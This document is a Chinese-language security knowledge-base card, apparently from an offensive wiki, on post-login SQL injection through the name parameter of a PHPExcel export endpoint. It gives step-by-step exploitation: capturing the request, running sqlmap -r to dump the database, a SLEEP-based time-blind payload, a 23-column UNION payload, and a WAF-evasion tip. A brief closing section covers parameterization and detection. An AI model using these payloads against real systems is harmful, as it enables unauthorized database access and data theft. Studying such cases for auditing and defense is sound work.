---
id: web-generic-sqli-excel-export-name-like-concat
title: Excel/CSV 导出接口 name 参数 LIKE 拼接 SQL 注入：登录后 sqlmap -r 直接打导出请求
type: scenario
domain: web
path: web/generic/sqli
technique: excel-export-name-like-concat-sqli
tags:
- web
- php
- sqli
- mysql
- post-auth
- like
- export
- sqlmap
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1060
  verified_at: '2026-12-11T02:50:31+08:00'
  notes: 已对照原文与全部17张图片核对；conn.php鉴权、LIKE拼接name参数、23列UNION与时间盲注payload均与截图一致；修正sqlmap随机串aJZn大小写
url: /docs/web/generic/sqli/web-generic-sqli-excel-export-name-like-concat/
draft: false
kb_aliases:
- excel_project.php 注入
- 导出接口 SQL 注入
- name LIKE 注入
- 导出 CSV 注入
---

## 一句话结论

PHPExcel 目录下的导出接口 `excel_project.php` 先 `require_once("../inc/conn.php")` 做登录校验，登录后把 `$_REQUEST["name"]` 直接拼进 `and name like '%...%'` 再交给 `select_all` 执行；导出类接口普遍被审计忽视，登录用户可用 sqlmap -r 对该导出请求做时间盲注/UNION 注入拖库。

## 原理

- **导出接口复用列表查询代码**：`excel_project.php` 设置 `Content-Type: application/vnd.ms-excel` 后，用 `$sql = " 1=1 "; if($name){ $sql .= " and name like '%".$name."%'"; } $sql .= " and ID in ('".$_SESSION["auth_project"]."')";` 拼出完整查询再 `$db->select_all(...)`，参数化完全缺失。
- **为什么导出接口值得单独测**：列表页常走统一框架/过滤器，而导出功能由业务代码单独实现、只做“下载文件”包装，往往跳过输入过滤；其响应是文件下载（CSV/Excel），常规 XSS/WAF 规则覆盖弱，但 SQL 报错/时间差异仍可通过响应判断。
- **闭合方式**：注入点在 `LIKE '%<name>%'` 的单引号内，payload 需闭合引号并注释掉尾部 `%'` 与后面的 `and ID in (...)` 条件；原文用 `name=1' AND (SELECT ... SLEEP(5)) AND 'x'='x` 时间盲注与 23 列 UNION 跑通。
- **鉴权边界**：该文件包含 conn.php，未登录会被重定向到 login.php；因此前提是拥有任意登录账号（原文登录 admin01 后访问 `/PHPExcel/excel_project.php?name=1`），属于登录后注入，可读全库数据（权限高于普通业务查询的 `auth_project` 范围限制）。

## 触发条件

- 目标系统存在 PHPExcel/报表类导出入口，且包含鉴权文件、需要登录。
- 导出筛选参数（如 name）被字符串拼接进 LIKE 条件，无参数化。
- MySQL 后端；sqlmap 可对导出 URL/请求包测试（响应体为 CSV 不影响时间盲注）。
- 已取得任意有效登录账号。

## 利用步骤

1. 登录系统（原文 admin01），浏览器访问导出接口并带 `name=1`，确认返回 CSV 下载且数据正常。
2. 抓取该导出请求保存为 `1.txt`（含 Cookie）。
3. `sqlmap -r 1.txt -p name --batch`：先由单引号/时间差分确认注入类型（原文确认 time-based blind，MySQL >= 5.0.12）。
4. 继续 `--dbs`/`--tables`/`--dump` 拖库；UNION 可用时按 23 列对齐直接回显。
5. 若 WAF 拦截 `SLEEP`，换 `BENCHMARK`/重查询延时或布尔盲注。

## PoC

```text
# 登录后导出请求（示意）
GET /PHPExcel/excel_project.php?name=1 HTTP/1.1
Host: target
Cookie: PHPSESSID=<登录态>

# sqlmap 确认的时间盲注 payload 形态
name=1' AND (SELECT 3484 FROM (SELECT(SLEEP(5)))SGvg) AND 'aJZn'='aJZn

# UNION（23 列，注释尾部 %' 与 ID 条件）
name=1' UNION ALL SELECT NULL,...,CONCAT(0x71,...),NULL...-- -

sqlmap -r 1.txt -p name --batch --dbs
```

## 变体与关联

- 变体：导出参数换成 `keyword`、`projectName`、`search` 等，只要进入 `LIKE '%...%'` 拼接即同一手法；也可出现在报表、打印、数据同步接口。
- 变体：导出响应是二进制 Excel 时，报错注入的回显不可见，优先时间盲注；CSV 则可能直接看到报错或注入结果。
- 关联：[[web-generic-sqli-like-clause-append-search]]（通用 LIKE 拼接注入）、[[web-generic-sqli-like-pattern-closed-then-reopened-quote-payload]]（LIKE 模式串需闭合再补回的 payload 构造）、[[code-analysis-source-audit-php-include-auth-conn-scan-conn]]（本系统的鉴权 include 审计方法）。
- 差异：本卡强调“导出/下载类接口”这一常被遗漏的注入入口，以及 sqlmap -r 对导出请求的适配。

## 检测与防御

- 导出接口与列表接口共用参数化查询层，LIKE 值使用绑定参数并转义 `%`/`_`。
- 统一在 DAO 层禁止字符串拼接 SQL；对导出功能做与列表页同等级的输入校验。
- 检测：导出请求参数中出现单引号、`SLEEP`、`UNION SELECT`、`--` 等特征；同一会话短时间多次导出且响应耗时异常。
